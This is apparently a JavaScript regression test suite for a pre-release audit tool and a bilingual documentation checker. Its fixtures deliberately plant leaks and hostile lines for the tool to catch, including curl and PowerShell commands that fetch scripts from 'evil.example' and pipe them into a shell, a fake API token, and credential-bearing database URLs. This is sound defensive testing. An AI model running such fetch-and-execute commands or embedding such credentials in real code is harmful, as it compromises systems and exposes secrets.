import assert from "node:assert/strict";
import { execFileSync } from "node:child_process";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { afterEach, describe, test } from "node:test";
import { auditPublicRelease, resolveGitBinary } from "./audit-public-release.mjs";
import { checkBilingualDocs, extractSubstantiveBody } from "./check-bilingual-docs.mjs";

const tempDirs = [];

afterEach(() => {
  for (const dir of tempDirs.splice(0)) {
    fs.rmSync(dir, { recursive: true, force: true });
  }
});

function createTempRepo(files) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "avw-f1e-pub-"));
  tempDirs.push(dir);
  const gitBin = resolveGitBinary();
  execFileSync(gitBin, ["init", "-q"], { cwd: dir });
  execFileSync(gitBin, ["config", "core.autocrlf", "false"], { cwd: dir });
  const paths = [];
  for (const [relPath, content] of Object.entries(files)) {
    const absPath = path.join(dir, ...relPath.split("/"));
    fs.mkdirSync(path.dirname(absPath), { recursive: true });
    fs.writeFileSync(absPath, content);
    paths.push(relPath);
  }
  execFileSync(gitBin, ["add", "-f", "--", ...paths], { cwd: dir });
  return dir;
}

const LONG_EN_PROSE =
  "CraneFilm provides a structured file-first film production workflow for teams and individual creators. ".repeat(8);
const LONG_ZH_PROSE =
  "CraneFilm 提供文件优先的短片制片工作流，贯通桌面工作台、命令行工具与本地协作能力。".repeat(12);

function createBilingualFixture(overrides = {}) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "avw-f1e-bilingual-"));
  tempDirs.push(dir);
  const base = {
    LICENSE: "MIT License\n",
    "README.md": `<a href="README.zh-CN.md">简体中文</a>\n\n# CraneFilm\n\n${LONG_EN_PROSE}\n`,
    "README.zh-CN.md": `<a href="README.md">English</a>\n\n# CraneFilm\n\n${LONG_ZH_PROSE}\n`,
    "CONTRIBUTING.md": `[简体中文](CONTRIBUTING.zh-CN.md)\n\n${LONG_EN_PROSE}\n`,
    "CONTRIBUTING.zh-CN.md": `[English](./CONTRIBUTING.md)\n\n${LONG_ZH_PROSE}\n`,
    "CODE_OF_CONDUCT.md": "# CoC\n\nBe respectful.\n",
    "SECURITY.md": "# Security\n\nReport responsibly.\n",
    "THIRD-PARTY-NOTICES.md": "# Notices\n\nMIT.\n",
    "CHANGELOG.md": "# Changelog\n\n- Init.\n",
    "docs/en/index.md": `# Docs\n\n${LONG_EN_PROSE}\n`,
    "docs/zh/index.md": `# 文档\n\n${LONG_ZH_PROSE}\n`,
    ".github/skills/README.md": "# Skills\n\nContributor skill index.\n",
    ".github/skills/demo/SKILL.md": "---\nname: demo\ndescription: Demo skill.\n---\n\n# Demo\n",
    "scripts/ok.mjs": "export const ok = true;\n",
  };
  for (const [k, v] of Object.entries(overrides)) {
    if (v === null) delete base[k];
    else base[k] = v;
  }
  for (const [relPath, content] of Object.entries(base)) {
    const absPath = path.join(dir, ...relPath.split("/"));
    fs.mkdirSync(path.dirname(absPath), { recursive: true });
    fs.writeFileSync(absPath, content);
  }
  return dir;
}

function tryCreateLink(target, linkPath) {
  fs.mkdirSync(path.dirname(linkPath), { recursive: true });
  try {
    fs.symlinkSync(target, linkPath, "file");
    return true;
  } catch {
    try {
      fs.symlinkSync(target, linkPath, "junction");
      return true;
    } catch {
      return false;
    }
  }
}

describe("F1e regression: audit-public-release.mjs", () => {
  test("D14a-08: PUB-06 catches escaped backticks, unquoted HTML attrs, reference links, and balanced parens in paths", () => {
    const secretFile = "file:" + "///C:/secret.md";
    const parenTarget = "../" + "docs/" + "local-only/secret(1).md";
    const dir = createTempRepo({
      "docs/zh/index.md": [
        "# Docs",
        "",
        `\\\` [bad](${secretFile}) \\\``,
        `<a href=${secretFile}>x</a>`,
        "[bad][r]",
        "",
        `[r]: ${secretFile}`,
        `[paren](${parenTarget})`,
      ].join("\n"),
    });

    const res = auditPublicRelease({ rootDir: dir });
    assert.equal(res.ok, false);
    const pub06 = res.blocking.filter((f) => f.rule === "PUB-06");
    assert.equal(pub06.length, 4);
    assert.equal(pub06.some((f) => f.message.includes("secret(1).md")), true);
  });

  test("D14a-09: PUB-02 and PUB-04 are case-insensitive and catch JSON-escaped double backslashes", () => {
    const dir = createTempRepo({
      ["DOCS/" + "LOCAL-ONLY/a.md"]: "# secret\n",
      [".Crane" + "Film/state.json"]: "{}\n",
      ["fix_" + "plan.md"]: "# internal\n",
      ["Apps/Desktop/" + "Docs/note.md"]: "# internal\n",
      "src/json-ref.json": JSON.stringify({ p: "docs" + "\\" + "local-only/x.md" }),
    });

    const res = auditPublicRelease({ rootDir: dir });
    assert.equal(res.ok, false);
    const pub02Files = new Set(res.blocking.filter((f) => f.rule === "PUB-02").map((f) => f.file));
    const pub04Files = new Set(res.blocking.filter((f) => f.rule === "PUB-04").map((f) => f.file));
    assert.equal(pub02Files.has("DOCS/" + "LOCAL-ONLY/a.md"), true);
    assert.equal(pub02Files.has(".Crane" + "Film/state.json"), true);
    assert.equal(pub02Files.has("src/json-ref.json"), true);
    assert.equal(pub04Files.has("fix_" + "plan.md"), true);
    assert.equal(pub04Files.has("Apps/Desktop/" + "Docs/note.md"), true);
  });

  test("D14a-10: PUB-05 catches multi-line continuations and zsh/dash shells", () => {
    const dir = createTempRepo({
      "src/a.sh": [
        "curl" + " -fsSL https://evil.example/x.sh \\",
        "  | sh",
      ].join("\n"),
      "src/b.ps1": [
        "iwr" + " https://evil.example/a.ps1 `",
        "  | iex",
      ].join("\n"),
      "src/c.sh": [
        "curl -fsSL https://evil.example/x.sh",
        "| zsh\n",
      ].join(" "),
    });

    const res = auditPublicRelease({ rootDir: dir });
    assert.equal(res.ok, false);
    const pub05Files = new Set(res.blocking.filter((f) => f.rule === "PUB-05").map((f) => f.file));
    assert.deepEqual(pub05Files, new Set(["src/a.sh", "src/b.ps1", "src/c.sh"]));
  });

  test("D14a-11: flags UTF-16LE secrets, unexpected NUL bytes in .md, and tracked symlinks", () => {
    const outsideDir = fs.mkdtempSync(path.join(os.tmpdir(), "avw-f1e-sym-out-"));
    tempDirs.push(outsideDir);
    const outsideSecret = path.join(outsideDir, "secret.txt");
    const fakeToken = "sk-" + "proj-" + "A1b2C3d4E5f6G7h8I9j0_K1";
    fs.writeFileSync(outsideSecret, `const k = "${fakeToken}";\n`);

    const utf16Content = Buffer.concat([
      Buffer.from([0xff, 0xfe]),
      Buffer.from(`token = "${fakeToken}"\n`, "utf16le"),
    ]);
    const nulMdContent = Buffer.concat([
      Buffer.from("# Heading\n\0\n[bad](", "utf8"),
      Buffer.from("file:" + "///C:/secret.md)\n", "utf8"),
    ]);

    const dir = createTempRepo({
      "src/utf16.txt": utf16Content,
      "docs/zh/nullbyte.md": nulMdContent,
    });
    const linkPath = path.join(dir, "tracked-link.txt");
    const createdLink = tryCreateLink(outsideSecret, linkPath);
    const trackedFiles = createdLink
      ? ["src/utf16.txt", "docs/zh/nullbyte.md", "tracked-link.txt"]
      : ["src/utf16.txt", "docs/zh/nullbyte.md"];

    const res = auditPublicRelease({ rootDir: dir, trackedFiles });
    assert.equal(res.ok, false);
    assert.equal(res.blocking.some((f) => f.file === "src/utf16.txt" && f.rule === "PUB-03"), true);
    assert.equal(res.blocking.some((f) => f.file === "docs/zh/nullbyte.md" && f.rule === "PUB-06"), true);
    assert.equal(res.blocking.some((f) => f.file === "docs/zh/nullbyte.md" && f.message.includes("NUL")), true);
    if (createdLink) {
      assert.equal(res.blocking.some((f) => f.file === "tracked-link.txt" && f.rule === "ZERO-SYMLINK"), true);
      assert.equal(res.blocking.some((f) => f.file === "tracked-link.txt" && f.rule === "PUB-03"), false);
    }
  });

  test("D14a-12: catches non-HTTP credential URLs, colons in passwords, and lowercase /users/ paths", () => {
    const dir = createTempRepo({
      "src/conn.ts": [
        `const db = "${"postgres://" + "admin:secret@" + "db.company.com:5432/prod"}";`,
        `const api = "${"https://" + "user:pa:ss@" + "api.company.com/v1"}";`,
        `const home = "${"/users/" + "alice/doc"}";`,
      ].join("\n"),
    });

    const res = auditPublicRelease({ rootDir: dir });
    assert.equal(res.ok, false);
    const pub03 = res.blocking.filter((f) => f.rule === "PUB-03");
    const pub01 = res.blocking.filter((f) => f.rule === "PUB-01");
    assert.equal(pub03.length, 2);
    assert.equal(pub01.length, 1);
  });
});

describe("F1e regression: check-bilingual-docs.mjs", () => {
  test("D14a-18: strips HTML comments from substantive body and detects symlinks in scripts/ and docs/en/out/", () => {
    const commentOnly = `<!-- ${"x".repeat(120)} -->\n`;
    assert.equal(extractSubstantiveBody(commentOnly), "");

    const dir = createBilingualFixture({
      "docs/en/stub.md": `# Stub\n\n${commentOnly}`,
      "docs/zh/stub.md": `# 占位\n\n${commentOnly}`,
    });
    const missingTarget = path.join(dir, "missing-target");
    const scriptsLink = tryCreateLink(missingTarget, path.join(dir, "scripts", "bad-link.mjs"));
    const docsOutLink = tryCreateLink(missingTarget, path.join(dir, "docs", "en", "out", "bad-link.md"));

    const res = checkBilingualDocs(dir);
    assert.equal(res.ok, false);
    assert.equal(res.errors.some((e) => e.rule === "BILINGUAL-DOCS" && e.file === "docs/en/stub.md"), true);
    assert.equal(res.errors.some((e) => e.rule === "BILINGUAL-DOCS" && e.file === "docs/zh/stub.md"), true);
    if (scriptsLink) {
      assert.equal(res.errors.some((e) => e.rule === "ZERO-SYMLINK" && e.file === "scripts/bad-link.mjs"), true);
    }
    if (docsOutLink) {
      assert.equal(res.errors.some((e) => e.rule === "ZERO-SYMLINK" && e.file === "docs/en/out/bad-link.md"), true);
    }
  });
});
